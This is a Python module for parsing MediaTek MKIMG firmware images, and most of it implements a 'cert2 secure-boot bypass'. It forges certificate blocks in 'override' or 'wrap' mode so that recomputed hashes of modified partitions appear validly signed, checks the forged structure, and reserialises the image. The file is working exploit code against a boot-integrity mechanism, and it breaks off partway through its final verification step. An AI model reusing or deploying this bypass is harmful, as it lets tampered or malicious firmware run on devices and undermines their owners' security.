from __future__ import annotations

import hashlib
import struct
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Set, Tuple

CERT_BYPASS_CHOICES: Tuple[str, ...] = ("auto", "override", "wrap", "off")
CERT_BYPASS_ACTIVE_MODES: Tuple[str, ...] = ("override", "wrap")

MTK_MAGIC = 0x58881688
MTK_EXT_MAGIC = 0x58891689
MTK_HEADER_STRUCT_SIZE = 512
MTK_BFBF_PREFIX_OFFSET = 0x4040

IMAGE_HASH_ALIGNMENT = 16
IMAGE_HASH_INDEX = 10
HEADER_HASH_INDEX = 14
IMAGE_HASH_OID_INDEX = IMAGE_HASH_INDEX - 1
HEADER_HASH_OID_INDEX = HEADER_HASH_INDEX - 1

_MAX_SANE_ALIGNMENT = 0x100000
_MAX_PARTITIONS = 256


class CertBypassError(ValueError):
    pass


@dataclass(frozen=True)
class _DerTlv:
    tag: bytes
    first_tag: int
    start: int
    content_start: int
    content_end: int
    end: int


def _der_encode_length(length: int) -> bytes:
    if length < 0:
        raise CertBypassError("negative DER length")
    if length < 0x80:
        return bytes([length])
    body = length.to_bytes((length.bit_length() + 7) // 8, "big")
    return bytes([0x80 | len(body)]) + body


def _der_encode_tlv(tag: bytes, content: bytes) -> bytes:
    return bytes(tag) + _der_encode_length(len(content)) + bytes(content)


def _der_bitstring(payload: bytes) -> bytes:
    return _der_encode_tlv(b"\x03", b"\x00" + bytes(payload))


def _der_read_tlv(buf: bytes, pos: int, end: int) -> _DerTlv:
    if pos >= end:
        raise CertBypassError("unexpected end of DER data")
    start = pos
    first = buf[pos]
    pos += 1
    if (first & 0x1F) == 0x1F:
        while True:
            if pos >= end:
                raise CertBypassError("truncated DER tag")
            b = buf[pos]
            pos += 1
            if not (b & 0x80):
                break
    tag = bytes(buf[start:pos])
    if pos >= end:
        raise CertBypassError("truncated DER length")
    lb = buf[pos]
    pos += 1
    if lb & 0x80:
        n = lb & 0x7F
        if n == 0:
            raise CertBypassError("indefinite DER lengths are not allowed")
        if n > 4 or pos + n > end:
            raise CertBypassError("invalid DER length")
        length = int.from_bytes(buf[pos : pos + n], "big")
        pos += n
    else:
        length = lb
    content_start = pos
    content_end = pos + length
    if content_end > end:
        raise CertBypassError("DER element exceeds enclosing buffer")
    return _DerTlv(
        tag=tag,
        first_tag=first,
        start=start,
        content_start=content_start,
        content_end=content_end,
        end=content_end,
    )


def _der_parse_children(buf: bytes, start: int, end: int) -> List[_DerTlv]:
    children: List[_DerTlv] = []
    pos = start
    while pos < end:
        node = _der_read_tlv(buf, pos, end)
        children.append(node)
        pos = node.end
    if pos != end:
        raise CertBypassError("DER children do not tile their enclosing element")
    return children


def _der_bitstring_octets(buf: bytes, node: _DerTlv) -> bytes:
    if node.first_tag != 0x03:
        raise CertBypassError("expected DER BIT STRING")
    if node.content_end - node.content_start < 1:
        raise CertBypassError("empty DER BIT STRING")
    unused = buf[node.content_start]
    if unused != 0:
        raise CertBypassError(f"unsupported BIT STRING unused-bits count: {unused}")
    return bytes(buf[node.content_start + 1 : node.content_end])


@dataclass
class Cert2Certificate:

    raw: bytes
    header_hash: bytes
    image_hash: bytes
    header_oid_tlv: bytes
    image_oid_tlv: bytes

    def matches(self, header_hash: bytes, image_hash: bytes) -> bool:
        return self.header_hash == bytes(header_hash) and self.image_hash == bytes(image_hash)

    def encode_with_hashes(self, header_hash: bytes, image_hash: bytes) -> bytes:
        if len(header_hash) != 32 or len(image_hash) != 32:
            raise CertBypassError("cert2 hashes must be 32-byte SHA-256 digests")
        root = _der_read_tlv(self.raw, 0, len(self.raw))
        if root.first_tag != 0x30:
            raise CertBypassError("cert2 root element is not a SEQUENCE")
        root_children = _der_parse_children(self.raw, root.content_start, root.content_end)
        if not root_children:
            raise CertBypassError("cert2 root SEQUENCE is empty")
        inner = root_children[0]
        if inner.first_tag != 0x30:
            raise CertBypassError("cert2 body is not a SEQUENCE")
        inner_children = _der_parse_children(self.raw, inner.content_start, inner.content_end)
        if len(inner_children) <= max(IMAGE_HASH_INDEX, HEADER_HASH_INDEX):
            raise CertBypassError("cert2 body has too few fields")

        parts: List[bytes] = []
        for idx, child in enumerate(inner_children):
            if idx == IMAGE_HASH_INDEX:
                parts.append(_der_bitstring(image_hash))
            elif idx == HEADER_HASH_INDEX:
                parts.append(_der_bitstring(header_hash))
            else:
                parts.append(self.raw[child.start : child.end])
        new_inner = _der_encode_tlv(inner.tag, b"".join(parts))

        root_parts: List[bytes] = [new_inner]
        for child in root_children[1:]:
            root_parts.append(self.raw[child.start : child.end])
        return _der_encode_tlv(root.tag, b"".join(root_parts))

    def build_override_block(self, header_hash: bytes, image_hash: bytes) -> bytes:
        if len(header_hash) != 32 or len(image_hash) != 32:
            raise CertBypassError("cert2 hashes must be 32-byte SHA-256 digests")
        content = (
            self.header_oid_tlv
            + _der_bitstring(header_hash)
            + self.image_oid_tlv
            + _der_bitstring(image_hash)
        )
        return _der_encode_tlv(b"\xA0", content)


def parse_cert2(raw: bytes) -> Cert2Certificate:
    raw = bytes(raw)
    root = _der_read_tlv(raw, 0, len(raw))
    if root.first_tag != 0x30:
        raise CertBypassError("cert2 root element is not a SEQUENCE (0x30)")
    if root.end != len(raw):
        raise CertBypassError(
            "unexpected trailing data after certificate (not a standard cert2?)"
        )
    root_children = _der_parse_children(raw, root.content_start, root.content_end)
    if not root_children:
        raise CertBypassError("cert2 root SEQUENCE is empty")
    inner = root_children[0]
    if inner.first_tag != 0x30:
        raise CertBypassError("cert2 body element is not a SEQUENCE")
    inner_children = _der_parse_children(raw, inner.content_start, inner.content_end)
    if len(inner_children) <= max(IMAGE_HASH_INDEX, HEADER_HASH_INDEX):
        raise CertBypassError(
            f"not in the expected MediaTek cert2 format: only {len(inner_children)} fields"
        )
    image_hash_node = inner_children[IMAGE_HASH_INDEX]
    header_hash_node = inner_children[HEADER_HASH_INDEX]
    image_oid_node = inner_children[IMAGE_HASH_OID_INDEX]
    header_oid_node = inner_children[HEADER_HASH_OID_INDEX]
    if image_oid_node.first_tag != 0x06 or header_oid_node.first_tag != 0x06:
        raise CertBypassError("cert2 hash OID fields are not OBJECT IDENTIFIER elements")
    image_hash = _der_bitstring_octets(raw, image_hash_node)
    header_hash = _der_bitstring_octets(raw, header_hash_node)
    if len(image_hash) != 32 or len(header_hash) != 32:
        raise CertBypassError(
            f"unexpected cert2 digest sizes: image={len(image_hash)} B, header={len(header_hash)} B"
        )
    return Cert2Certificate(
        raw=raw,
        header_hash=header_hash,
        image_hash=image_hash,
        header_oid_tlv=raw[header_oid_node.start : header_oid_node.end],
        image_oid_tlv=raw[image_oid_node.start : image_oid_node.end],
    )


def extract_existing_cert2(raw: bytes) -> Optional[Cert2Certificate]:
    raw = bytes(raw)
    if not raw:
        return None
    try:
        node = _der_read_tlv(raw, 0, len(raw))
    except CertBypassError:
        return None
    if node.first_tag == 0x03:
        try:
            inner = _der_bitstring_octets(raw, node)
            return parse_cert2(inner)
        except CertBypassError:
            return None
    if node.first_tag == 0xA0:
        try:
            return parse_cert2(raw[node.end :])
        except CertBypassError:
            return None
    return None


def build_cert2_bypass(
    cert: Cert2Certificate,
    header_hash: bytes,
    image_hash: bytes,
    mode: str,
) -> bytes:
    mode = str(mode).strip().lower()
    if mode == "override":
        return cert.build_override_block(header_hash, image_hash) + cert.raw
    if mode == "wrap":
        verified_copy = _der_bitstring(cert.raw)
        forged_copy = cert.encode_with_hashes(header_hash, image_hash)
        return verified_copy + forged_copy
    raise CertBypassError(f"unsupported cert2 bypass mode: {mode!r}")


def verify_cert2_bypass_structure(
    original_cert2: bytes,
    bypassed_cert2: bytes,
    header_hash: bytes,
    image_hash: bytes,
    mode: str,
) -> Tuple[bool, str]:
    mode = str(mode).strip().lower()
    original_cert2 = bytes(original_cert2)
    bypassed_cert2 = bytes(bypassed_cert2)
    try:
        original = parse_cert2(original_cert2)
        if mode == "override":
            node = _der_read_tlv(bypassed_cert2, 0, len(bypassed_cert2))
            if node.first_tag != 0xA0:
                return False, "override payload does not start with an ASN.1 [0] block"
            expected_block = original.build_override_block(header_hash, image_hash)
            if bypassed_cert2[: node.end] != expected_block:
                return False, "override hash block content does not match computed partition hashes"
            if bypassed_cert2[node.end :] != original_cert2:
                return False, "override payload no longer carries the original cert2 byte-for-byte"
            fields = _der_parse_children(bypassed_cert2, node.content_start, node.content_end)
            if len(fields) != 4 or fields[0].first_tag != 0x06 or fields[1].first_tag != 0x03:
                return False, "override hash block field layout is unexpected"
            return True, (
                f"override [0] block ({node.end} B) advertises matching header/image SHA-256 "
                f"followed by the original {len(original_cert2)} B cert2"
            )
        if mode == "wrap":
            node = _der_read_tlv(bypassed_cert2, 0, len(bypassed_cert2))
            if node.first_tag != 0x03:
                return False, "wrap payload does not start with a DER BIT STRING"
            wrapped = _der_bitstring_octets(bypassed_cert2, node)
            if wrapped != original_cert2:
                return False, "wrapped BIT STRING does not contain the original cert2"
            forged_raw = bypassed_cert2[node.end :]
            forged = parse_cert2(forged_raw)
            if not forged.matches(header_hash, image_hash):
                return False, "forged certificate hashes do not match computed partition hashes"
            return True, (
                f"BIT STRING ({node.end} B) wraps the original {len(original_cert2)} B cert2 "
                f"followed by a {len(forged_raw)} B re-encoded cert2 carrying matching hashes"
            )
        return False, f"unsupported cert2 bypass mode: {mode}"
    except CertBypassError as exc:
        return False, f"cert2 bypass structure verification failed: {exc}"


def _align_up(value: int, alignment: int) -> int:
    if alignment <= 1:
        return value
    return (value + alignment - 1) & ~(alignment - 1)


def _effective_alignment(raw_alignment: int, is_extended: bool) -> int:
    align = raw_alignment if is_extended else 8
    if align <= 1 or align > _MAX_SANE_ALIGNMENT:
        return 1
    return align


def _decode_name(raw_name: bytes) -> str:
    return raw_name.split(b"\x00", 1)[0].decode("ascii", errors="replace").strip()


def _u32(buf: bytes, off: int) -> int:
    return struct.unpack_from("<I", buf, off)[0]


def _patch_u32(buf: bytearray, off: int, value: int) -> None:
    struct.pack_into("<I", buf, off, value & 0xFFFFFFFF)


@dataclass
class _ParsedHeader:
    name: str
    is_extended: bool
    header_size: int
    data_size: int
    alignment: int
    image_list_end: int
    memory_address: int
    mode: int
    image_type_group: int
    image_type_id: int
    hdr_version: int


def _parse_mkimg_header(raw: bytes, pos: int) -> _ParsedHeader:
    if pos + MTK_HEADER_STRUCT_SIZE > len(raw):
        raise CertBypassError(f"truncated MKIMG header at offset 0x{pos:x}")
    magic = _u32(raw, pos)
    if magic != MTK_MAGIC:
        raise CertBypassError(f"invalid MKIMG magic 0x{magic:08x} at offset 0x{pos:x}")
    dsize = _u32(raw, pos + 4)
    name = _decode_name(raw[pos + 8 : pos + 40])
    maddr = _u32(raw, pos + 40)
    mode = _u32(raw, pos + 44)
    ext_magic = _u32(raw, pos + 48)
    hdr_size_field = _u32(raw, pos + 52)
    hdr_version = _u32(raw, pos + 56)
    image_type_id = raw[pos + 60]
    image_type_group = raw[pos + 63]
    image_list_end = _u32(raw, pos + 64)
    alignment_field = _u32(raw, pos + 68)
    dsize_ext = _u32(raw, pos + 72)
    maddr_ext = _u32(raw, pos + 76)

    is_extended = ext_magic == MTK_EXT_MAGIC
    if is_extended:
        if hdr_size_field < MTK_HEADER_STRUCT_SIZE or hdr_size_field > _MAX_SANE_ALIGNMENT:
            raise CertBypassError(
                f"partition {name!r} has unsupported extended header size {hdr_size_field:#x}"
            )
        header_size = hdr_size_field
        data_size = (dsize_ext << 32) | dsize
        memory_address = (maddr_ext << 32) | maddr
    else:
        header_size = MTK_HEADER_STRUCT_SIZE
        data_size = dsize
        memory_address = maddr

    if name.lower().startswith("cert"):
        memory_address = 0

    return _ParsedHeader(
        name=name,
        is_extended=is_extended,
        header_size=header_size,
        data_size=data_size,
        alignment=_effective_alignment(alignment_field, is_extended),
        image_list_end=image_list_end,
        memory_address=memory_address,
        mode=mode,
        image_type_group=image_type_group,
        image_type_id=image_type_id,
        hdr_version=hdr_version,
    )


@dataclass
class MtklkCertPartition:

    name: str
    cert_type: str
    header_offset: int
    header_size: int
    data_offset: int
    data: bytes
    alignment: int
    is_extended: bool
    image_list_end: int
    header_raw: bytes

    def to_dict(self) -> Dict[str, Any]:
        return {
            "name": self.name,
            "cert_type": self.cert_type,
            "header_offset": f"0x{self.header_offset:x}",
            "header_size": self.header_size,
            "data_offset": f"0x{self.data_offset:x}",
            "data_size": len(self.data),
            "data_sha256": hashlib.sha256(self.data).hexdigest(),
            "alignment": self.alignment,
            "is_extended": self.is_extended,
            "image_list_end": self.image_list_end,
        }


@dataclass
class MtklkPartition:

    index: int
    name: str
    header_offset: int
    header_size: int
    data_offset: int
    data: bytes
    alignment: int
    is_extended: bool
    image_list_end: int
    memory_address: Optional[int]
    mode: int
    image_type_group: int
    image_type_id: int
    header_raw: bytes
    certs: List[MtklkCertPartition] = field(default_factory=list)

    @property
    def cert1(self) -> Optional[MtklkCertPartition]:
        for cert in self.certs:
            if cert.cert_type == "cert1":
                return cert
        return self.certs[0] if self.certs else None

    @property
    def cert2(self) -> Optional[MtklkCertPartition]:
        for cert in self.certs:
            if cert.cert_type == "cert2":
                return cert
        return self.certs[1] if len(self.certs) >= 2 else None

    def compute_hashes(self) -> Tuple[bytes, bytes]:
        header_hash = hashlib.sha256(self.header_raw[:MTK_HEADER_STRUCT_SIZE]).digest()
        data = bytes(self.data)
        padding = (-len(data)) % IMAGE_HASH_ALIGNMENT
        image_hash = hashlib.sha256(data + b"\x00" * padding).digest()
        return header_hash, image_hash

    def cert2_status(self) -> Optional[bool]:
        cert2 = self.cert2
        if cert2 is None:
            return None
        try:
            cert = parse_cert2(cert2.data)
        except CertBypassError:
            return None
        header_hash, image_hash = self.compute_hashes()
        return cert.matches(header_hash, image_hash)

    def to_dict(self) -> Dict[str, Any]:
        header_hash, image_hash = self.compute_hashes()
        cert2 = self.cert2
        cert2_info: Optional[Dict[str, Any]] = None
        if cert2 is not None:
            info: Dict[str, Any] = {
                "name": cert2.name,
                "header_offset": f"0x{cert2.header_offset:x}",
                "data_offset": f"0x{cert2.data_offset:x}",
                "data_size": len(cert2.data),
            }
            try:
                parsed = parse_cert2(cert2.data)
                info.update(
                    {
                        "parseable": True,
                        "embedded_header_hash": parsed.header_hash.hex(),
                        "embedded_image_hash": parsed.image_hash.hex(),
                        "hashes_match_partition": parsed.matches(header_hash, image_hash),
                    }
                )
            except CertBypassError as exc:
                info.update({"parseable": False, "error": str(exc)})
            cert2_info = info
        return {
            "index": self.index,
            "name": self.name,
            "header_offset": f"0x{self.header_offset:x}",
            "header_size": self.header_size,
            "data_offset": f"0x{self.data_offset:x}",
            "data_size": len(self.data),
            "alignment": self.alignment,
            "is_extended": self.is_extended,
            "image_list_end": self.image_list_end,
            "memory_address": (
                f"0x{self.memory_address:x}" if self.memory_address is not None else None
            ),
            "header_sha256": header_hash.hex(),
            "image_sha256": image_hash.hex(),
            "certs": [c.name for c in self.certs],
            "cert2": cert2_info,
        }


@dataclass
class MtklkImage:

    prefix: bytes
    trailing: bytes
    partitions: List[MtklkPartition]
    original_size: int = 0
    source_sha256: str = ""

    @classmethod
    def parse(cls, raw: bytes) -> "MtklkImage":
        raw = bytes(raw)
        if len(raw) < MTK_HEADER_STRUCT_SIZE:
            raise CertBypassError(f"file too small for an MKIMG container ({len(raw)} bytes)")

        base = 0
        prefix = b""
        if raw[:4] == b"BFBF":
            if (
                len(raw) >= MTK_BFBF_PREFIX_OFFSET + MTK_HEADER_STRUCT_SIZE
                and _u32(raw, MTK_BFBF_PREFIX_OFFSET) == MTK_MAGIC
            ):
                base = MTK_BFBF_PREFIX_OFFSET
                prefix = raw[:base]
            else:
                raise CertBypassError(
                    "BFBF-wrapped file does not contain an MKIMG header at offset 0x4040"
                )

        if _u32(raw, base) != MTK_MAGIC:
            raise CertBypassError(
                f"invalid MKIMG magic 0x{_u32(raw, base):08x} at offset 0x{base:x}"
            )

        partitions: List[MtklkPartition] = []
        last_partition: Optional[MtklkPartition] = None
        pos = base
        consumed = base
        for _ in range(_MAX_PARTITIONS):
            header = _parse_mkimg_header(raw, pos)
            data_offset = pos + header.header_size
            data_end = data_offset + header.data_size
            if data_end > len(raw):
                raise CertBypassError(
                    f"partition {header.name!r} at offset 0x{pos:x} declares {header.data_size} bytes "
                    f"of data, exceeding file size"
                )
            chunk = raw[data_offset:data_end]
            header_raw = raw[pos : pos + header.header_size]
            aligned_end = _align_up(data_end, header.alignment)

            if header.name.lower().startswith("cert"):
                if last_partition is None:
                    raise CertBypassError(
                        "certificate partition placed before any loadable partition"
                    )
                low = header.name.lower()
                if low.startswith("cert2"):
                    cert_type = "cert2"
                elif low.startswith("cert1"):
                    cert_type = "cert1"
                else:
                    cert_type = "cert"
                last_partition.certs.append(
                    MtklkCertPartition(
                        name=header.name,
                        cert_type=cert_type,
                        header_offset=pos,
                        header_size=header.header_size,
                        data_offset=data_offset,
                        data=chunk,
                        alignment=header.alignment,
                        is_extended=header.is_extended,
                        image_list_end=header.image_list_end,
                        header_raw=header_raw,
                    )
                )
            else:
                if any(p.name == header.name for p in partitions):
                    raise CertBypassError(f"duplicate partition name: {header.name!r}")
                part = MtklkPartition(
                    index=len(partitions),
                    name=header.name,
                    header_offset=pos,
                    header_size=header.header_size,
                    data_offset=data_offset,
                    data=chunk,
                    alignment=header.alignment,
                    is_extended=header.is_extended,
                    image_list_end=header.image_list_end,
                    memory_address=header.memory_address,
                    mode=header.mode,
                    image_type_group=header.image_type_group,
                    image_type_id=header.image_type_id,
                    header_raw=header_raw,
                )
                partitions.append(part)
                last_partition = part

            consumed = aligned_end
            if header.is_extended and (header.image_list_end & 0xFFFFFFFF) == 1:
                break
            next_pos = aligned_end
            if next_pos + MTK_HEADER_STRUCT_SIZE > len(raw):
                break
            if _u32(raw, next_pos) != MTK_MAGIC:
                break
            pos = next_pos
        else:
            raise CertBypassError("too many MKIMG partitions (possible corrupt header chain)")

        if not partitions:
            raise CertBypassError("no loadable MKIMG partitions found")

        trailing = raw[consumed:] if consumed < len(raw) else b""
        return cls(
            prefix=prefix,
            trailing=trailing,
            partitions=partitions,
            original_size=len(raw),
            source_sha256=hashlib.sha256(raw).hexdigest(),
        )

    def find_partition(self, name: str) -> Optional[MtklkPartition]:
        for part in self.partitions:
            if part.name == name:
                return part
        return None

    @staticmethod
    def _emit_header(
        header_raw: bytes,
        data_size: int,
        is_extended: bool,
        image_list_end: int,
    ) -> bytes:
        buf = bytearray(header_raw)
        _patch_u32(buf, 4, data_size)
        if is_extended:
            _patch_u32(buf, 72, data_size >> 32)
        _patch_u32(buf, 64, image_list_end)
        return bytes(buf)

    @staticmethod
    def _emit_record(
        header_raw: bytes,
        data: bytes,
        alignment: int,
        is_extended: bool,
        image_list_end: int,
    ) -> bytes:
        header = MtklkImage._emit_header(header_raw, len(data), is_extended, image_list_end)
        pad_len = (-len(data)) % alignment if alignment > 1 else 0
        return header + data + (b"\x00" * pad_len)

    def serialize(self) -> bytes:
        if not self.partitions:
            return self.prefix + self.trailing

        last_part = self.partitions[-1]
        last_cert_count = len(last_part.certs)

        out = bytearray(self.prefix)
        for p_idx, part in enumerate(self.partitions):
            p_end = 1 if (p_idx == len(self.partitions) - 1 and last_cert_count == 0) else 0
            out.extend(
                self._emit_record(
                    part.header_raw, part.data, part.alignment, part.is_extended, p_end
                )
            )
            for c_idx, cert in enumerate(part.certs):
                c_end = 1 if (p_idx == len(self.partitions) - 1 and c_idx == last_cert_count - 1) else 0
                out.extend(
                    self._emit_record(
                        cert.header_raw,
                        cert.data,
                        cert.alignment,
                        cert.is_extended,
                        c_end,
                    )
                )
        out.extend(self.trailing)
        return bytes(out)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "prefix_bytes": len(self.prefix),
            "trailing_bytes": len(self.trailing),
            "original_size": self.original_size,
            "source_sha256": self.source_sha256,
            "partitions": [p.to_dict() for p in self.partitions],
        }


def normalize_cert_bypass_mode(value: Any) -> str:
    if value is None:
        return "auto"
    if isinstance(value, bool):
        return "auto" if value else "off"
    s = str(value).strip().strip('"').strip("'").lower()
    if not s:
        return "auto"
    if s == "auto":
        return "auto"
    if s in ("override", "wrap"):
        return s
    if s in ("off", "none", "disabled", "disable", "no", "false", "0", "n"):
        return "off"
    raise CertBypassError(
        f"unsupported cert2 bypass mode {value!r} (expected one of: {', '.join(CERT_BYPASS_CHOICES)})"
    )


def _looks_like_mtk_container(raw: bytes) -> bool:
    if len(raw) < 4:
        return False
    if raw[:4] == b"BFBF":
        return True
    return _u32(raw, 0) == MTK_MAGIC


@dataclass
class CertBypassPartitionEntry:
    partition: str
    status: str
    mode: Optional[str] = None
    cert2_name: Optional[str] = None
    cert2_header_offset: Optional[int] = None
    original_cert2_size: Optional[int] = None
    new_cert2_size: Optional[int] = None
    header_hash: Optional[str] = None
    image_hash: Optional[str] = None
    embedded_header_hash: Optional[str] = None
    embedded_image_hash: Optional[str] = None
    hash_matched_before: Optional[bool] = None
    structure_verified: bool = False
    note: str = ""

    def to_dict(self) -> Dict[str, Any]:
        return {
            "partition": self.partition,
            "status": self.status,
            "mode": self.mode,
            "cert2_name": self.cert2_name,
            "cert2_header_offset": (
                f"0x{self.cert2_header_offset:x}" if self.cert2_header_offset is not None else None
            ),
            "original_cert2_size": self.original_cert2_size,
            "new_cert2_size": self.new_cert2_size,
            "header_hash": self.header_hash,
            "image_hash": self.image_hash,
            "embedded_header_hash": self.embedded_header_hash,
            "embedded_image_hash": self.embedded_image_hash,
            "hash_matched_before": self.hash_matched_before,
            "structure_verified": self.structure_verified,
            "note": self.note,
        }


@dataclass
class CertBypassResult:
    requested_mode: str = "auto"
    effective_mode: Optional[str] = None
    status: str = "disabled"
    applied: bool = False
    is_mtk_container: bool = False
    original_size: int = 0
    new_size: int = 0
    size_delta: int = 0
    original_sha256: str = ""
    new_sha256: str = ""
    bypassed_partitions: List[str] = field(default_factory=list)
    entries: List[CertBypassPartitionEntry] = field(default_factory=list)
    structure_verified: bool = False
    target_partition: Optional[str] = None
    trailing_zero_padding_trimmed: int = 0
    notes: List[str] = field(default_factory=list)
    warnings: List[str] = field(default_factory=list)
    errors: List[str] = field(default_factory=list)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "requested_mode": self.requested_mode,
            "effective_mode": self.effective_mode,
            "status": self.status,
            "applied": self.applied,
            "is_mtk_container": self.is_mtk_container,
            "original_size": self.original_size,
            "new_size": self.new_size,
            "size_delta": self.size_delta,
            "original_sha256": self.original_sha256,
            "new_sha256": self.new_sha256,
            "bypassed_partitions": self.bypassed_partitions,
            "entries": [e.to_dict() for e in self.entries],
            "structure_verified": self.structure_verified,
            "target_partition": self.target_partition,
            "trailing_zero_padding_trimmed": self.trailing_zero_padding_trimmed,
            "notes": self.notes,
            "warnings": self.warnings,
            "errors": self.errors,
        }


def inspect_mtk_image(raw: bytes) -> Dict[str, Any]:
    raw = bytes(raw)
    info: Dict[str, Any] = {
        "is_mtk_container": _looks_like_mtk_container(raw),
        "parsed": False,
        "error": None,
        "size": len(raw),
        "partitions": [],
    }
    if not info["is_mtk_container"]:
        return info
    try:
        image = MtklkImage.parse(raw)
    except CertBypassError as exc:
        info["error"] = str(exc)
        return info
    info["parsed"] = True
    info.update(image.to_dict())
    return info


def _select_target_partition(
    partitions: List[MtklkPartition],
    target_partition: Optional[str],
    target_payload_offset: Optional[int],
) -> Optional[MtklkPartition]:
    if target_partition:
        matches = [p for p in partitions if p.name == target_partition]
        if len(matches) == 1:
            return matches[0]
    if target_payload_offset is not None:
        for p in partitions:
            if p.data_offset == target_payload_offset:
                return p
    return None


def try_apply_cert_bypass(
    raw: bytes,
    mode: Any = "auto",
    *,
    target_partition: Optional[str] = None,
    target_payload_offset: Optional[int] = None,
) -> Tuple[bytes, CertBypassResult]:
    raw = bytes(raw)
    res = CertBypassResult(
        requested_mode=str(mode if mode is not None else "auto"),
        original_size=len(raw),
        new_size=len(raw),
        original_sha256=hashlib.sha256(raw).hexdigest(),
        new_sha256=hashlib.sha256(raw).hexdigest(),
        is_mtk_container=_looks_like_mtk_container(raw),
    )
    try:
        norm = normalize_cert_bypass_mode(mode)
    except CertBypassError as exc:
        res.requested_mode = str(mode)
        res.status = "error"
        res.errors.append(str(exc))
        return raw, res

    res.requested_mode = norm
    if norm == "off":
        res.status = "disabled"
        res.notes.append("cert2 secure-boot bypass disabled by configuration")
        return raw, res

    effective = "override" if norm == "auto" else norm
    res.effective_mode = effective

    if not res.is_mtk_container:
        res.status = "not_applicable"
        res.notes.append(
            "input is not a MediaTek MKIMG container (no cert2 certificate partitions to bypass)"
        )
        return raw, res

    try:
        image = MtklkImage.parse(raw)
    except CertBypassError as exc:
        res.status = "parse_failed"
        res.errors.append(f"could not parse MediaTek MKIMG container: {exc}")
        return raw, res

    target = _select_target_partition(image.partitions, target_partition, target_payload_offset)
    if target is not None:
        res.target_partition = target.name

    any_cert2 = False
    pending: List[Tuple[MtklkPartition, MtklkCertPartition, Cert2Certificate, bytes, bytes]] = []
    pre_bypassed: Set[str] = set()
    failures: List[str] = []

    for part in image.partitions:
        header_hash, image_hash = part.compute_hashes()
        cert2 = part.cert2
        entry = CertBypassPartitionEntry(
            partition=part.name,
            status="no_cert2",
            header_hash=header_hash.hex(),
            image_hash=image_hash.hex(),
            note="partition has no cert2 certificate",
        )
        if cert2 is None:
            res.entries.append(entry)
            continue

        any_cert2 = True
        entry.cert2_name = cert2.name
        entry.cert2_header_offset = cert2.header_offset
        entry.original_cert2_size = len(cert2.data)
        entry.new_cert2_size = len(cert2.data)

        cert: Optional[Cert2Certificate] = None
        matched = False
        existing_bypass = False
        try:
            cert = parse_cert2(cert2.data)
            matched = cert.matches(header_hash, image_hash)
        except CertBypassError as exc:
            underlying = extract_existing_cert2(cert2.data)
            if underlying is not None:
                cert = underlying
                existing_bypass = True
                try:
                    matched = build_cert2_bypass(cert, header_hash, image_hash, "wrap") == bytes(cert2.data)
                except CertBypassError:
                    matched = False
            else:
                entry.status = "unparseable_cert2"
                entry.note = f"cert2 could not be parsed as DER certificate: {exc}"
                is_target = target is not None and part is target
                if is_target or target is None:
                    failures.append(f"partition {part.name!r}: {entry.note}")
                else:
                    res.warnings.append(f"partition {part.name!r}: {entry.note} (skipped)")
                res.entries.append(entry)
                continue

        entry.embedded_header_hash = cert.header_hash.hex()
        entry.embedded_image_hash = cert.image_hash.hex()
        entry.hash_matched_before = matched
        if matched:
            entry.status = "already_matching"
            if existing_bypass:
                entry.mode = "wrap"
                entry.note = "cert2 already carries a matching bypass block; left untouched"
            else:
                entry.note = "cert2 digests already match this partition; left untouched"
            res.entries.append(entry)
            continue

        if existing_bypass:
            pre_bypassed.add(part.name)
        pending.append((part, cert2, cert, header_hash, image_hash))
        entry.status = "pending"
        res.entries.append(entry)

    if not any_cert2:
        res.status = "no_cert2"
        res.notes.append("no cert2 certificate partition found; secure-boot bypass is not required")
        if target is None:
            res.notes.append(
                "partitions found: " + ", ".join(p.name for p in image.partitions)
            )
        return raw, res

    if not pending:
        if failures:
            res.status = "error"
            res.errors.extend(failures)
            return raw, res
        res.status = "already_valid"
        res.notes.append("every cert2 already matches its partition; nothing to bypass")
        return raw, res

    entry_by_partition = {e.partition: e for e in res.entries}
    built: List[Tuple[MtklkPartition, MtklkCertPartition, bytes, bytes, bytes, str, str]] = []
    part_modes: Dict[str, str] = {}
    genuine_cert_raw: Dict[str, bytes] = {}
    for part, cert2, cert, header_hash, image_hash in pending:
        entry = entry_by_partition.get(part.name)
        mode_for_part = "wrap" if part.name in pre_bypassed else effective
        try:
            new_cert2 = build_cert2_bypass(cert, header_hash, image_hash, mode_for_part)
            ok, detail = verify_cert2_bypass_structure(
                cert.raw, new_cert2, header_hash, image_hash, mode_for_part
            )
        except CertBypassError as exc:
            ok, detail, new_cert2 = False, str(exc), b""
        if not ok:
            msg = f"partition {part.name!r}: {detail}"
            is_target = target is not None and part is target
            if is_target or target is None:
                failures.append(msg)
            else:
                res.warnings.append(msg + " (skipped)")
            if entry is not None:
                entry.status = "failed"
                entry.note = detail
            continue
        built.append((part, cert2, new_cert2, header_hash, image_hash, detail, mode_for_part))
        part_modes[part.name] = mode_for_part
        genuine_cert_raw[part.name] = bytes(cert.raw)

    if failures:
        res.status = "error"
        res.errors.extend(failures)
        return raw, res

    if not built:
        res.status = "error"
        res.errors.append("no cert2 bypass payload could be constructed")
        return raw, res

    used_modes = set(part_modes.values())
    if used_modes == {"wrap"} and effective != "wrap":
        res.effective_mode = "wrap"
        effective = "wrap"
        res.notes.append(
            "existing wrap-signed cert2 detected; re-signed with wrap to preserve the verified certificate chain"
        )
    if pre_bypassed:
        res.notes.append(
            "existing cert2 bypass block detected and re-signed on: " + ", ".join(sorted(pre_bypassed))
        )

    expected_payloads = {p.name: bytes(p.data) for p in image.partitions}
    original_cert2_data = {p.name: bytes(p.cert2.data) for p in image.partitions if p.cert2 is not None}

    for part, cert2, new_cert2, header_hash, image_hash, detail, mode_for_part in built:
        cert2.data = new_cert2
        entry = entry_by_partition.get(part.name)
        if entry is not None:
            entry.status = "bypassed"
            entry.mode = mode_for_part
            entry.new_cert2_size = len(new_cert2)
            entry.structure_verified = True
            entry.note = detail
        res.bypassed_partitions.append(part.name)

    try:
        new_raw = image.serialize()
    except Exception as exc:
        res.status = "error"
        res.errors.append(f"failed to rebuild MediaTek image: {exc}")
        return raw, res

    if len(new_raw) > len(raw):
        growth = len(new_raw) - len(raw)
        trailing = image.trailing
        if len(trailing) >= growth and not any(trailing[len(trailing) - growth :]):
            new_raw = new_raw[:-growth]
            res.trailing_zero_padding_trimmed = growth

    verify_errors: List[str] = []
    try:
        rebuilt = MtklkImage.parse(new_raw)
    except CertBypassError as exc:
        rebuilt = None
        verify_errors.append(f"rebuilt image cannot be re-parsed: {exc}")

